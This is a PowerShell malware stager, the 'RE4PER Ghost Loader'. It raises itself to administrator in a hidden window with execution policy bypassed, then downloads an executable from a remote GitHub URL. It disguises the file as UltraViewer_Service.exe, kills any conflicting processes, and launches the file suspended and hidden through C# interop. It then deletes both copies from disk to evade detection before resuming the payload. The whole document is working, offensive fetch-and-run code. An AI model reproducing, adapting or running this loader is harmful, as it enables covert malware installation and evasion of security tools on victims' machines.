# ============================================================
# RE4PER STAGER — C++ Ghost Loader
# Downloads .tmp -> Starts as RealName.exe -> Deletes file -> Runs
# ============================================================

# ---- CONFIG ----
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$RealName     = "UltraViewer_Service.exe"
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir "~WRL087ds.tmp"
$RealPath     = Join-Path $TempDir $RealName

# ---- HELPERS ----
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Get-Payload {
    param([string]$url, [string]$dest)
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
    try { $wc.DownloadFile($url, $dest); return $true } catch { return $false } finally { $wc.Dispose() }
}

function Test-PE {
    param([string]$path)
    if (-not (Test-Path $path)) { return $false }
    $fs = [System.IO.File]::OpenRead($path)
    try {
        $br = New-Object System.IO.BinaryReader($fs)
        if ($fs.Length -lt 64) { return $false }
        $fs.Position = 0
        if ($br.ReadUInt16() -ne 0x5A4D) { return $false }
        $fs.Position = 0x3C
        $peOff = $br.ReadUInt32()
        if ($peOff -ge $fs.Length - 4) { return $false }
        $fs.Position = $peOff
        return ($br.ReadUInt32() -eq 0x00004550)
    } catch { return $false } finally { $fs.Close() }
}

function Stop-Conflicts {
    param([string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return }
    $base = $Name -replace '\.exe$', ''
    Get-Process -Name $base -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
}

# ---- C# INTEROP (GHOST LAUNCHER) ----
$code = @"
using System;
using System.Runtime.InteropServices;

public class GhostLauncher {
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool CreateProcess(
        string lpApplicationName, string lpCommandLine,
        IntPtr lpProcessAttributes, IntPtr lpThreadAttributes,
        bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment,
        string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo,
        out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool ResumeThread(IntPtr hThread);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO {
        public uint cb; public string lpReserved; public string lpDesktop; public string lpTitle;
        public uint dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2; public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess, hThread; public uint dwProcessId, dwThreadId;
    }

    public static PROCESS_INFORMATION StartSuspended(string realPath) {
        STARTUPINFO si = new STARTUPINFO();
        si.cb = (uint)Marshal.SizeOf(si);
        si.dwFlags = 0x00000001; // STARTF_USESHOWWINDOW
        si.wShowWindow = 0;      // SW_HIDE
        PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
        
        // CREATE_SUSPENDED (0x04) | CREATE_NO_WINDOW (0x08000000)
        uint flags = 0x00000004 | 0x08000000;

        if (!CreateProcess(realPath, null, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, System.IO.Path.GetDirectoryName(realPath), ref si, out pi)) {
            throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        }
        return pi;
    }

    public static void Resume(PROCESS_INFORMATION pi) {
        ResumeThread(pi.hThread);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
}
"@

Add-Type -TypeDefinition $code -Language CSharp

# ---- MAIN ----
# 1. Auto-elevate
if (-not (Test-Admin)) {
    $self = $MyInvocation.MyCommand.Path
    if ($self) {
        Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$self`"" -Verb RunAs -WindowStyle Hidden
        [System.Environment]::Exit(0)
    }
}

# 2. Download & Verify
if (-not (Get-Payload -url $PayloadUrl -dest $StagePath)) { [System.Environment]::Exit(1) }
if (-not (Test-PE -path $StagePath)) { Remove-Item $StagePath -Force; [System.Environment]::Exit(1) }

# 3. Copy to Real Name
try { Copy-Item -Path $StagePath -Destination $RealPath -Force } catch { [System.Environment]::Exit(1) }

# 4. Kill conflicts
Stop-Conflicts -Name $RealName

# 5. Start Suspended under Real Name
try {
    $pi = [GhostLauncher]::StartSuspended($RealPath)
} catch {
    [System.Environment]::Exit(1)
}

# 6. Delete BOTH the .tmp and the .exe from disk
# Windows keeps the file lock in memory, so the process runs perfectly.
Start-Sleep -Milliseconds 200
Remove-Item $StagePath -Force -ErrorAction SilentlyContinue
Remove-Item $RealPath -Force -ErrorAction SilentlyContinue

# 7. Resume the C++ payload
[GhostLauncher]::Resume($pi)

# 8. Exit PowerShell
[System.Environment]::Exit(0)
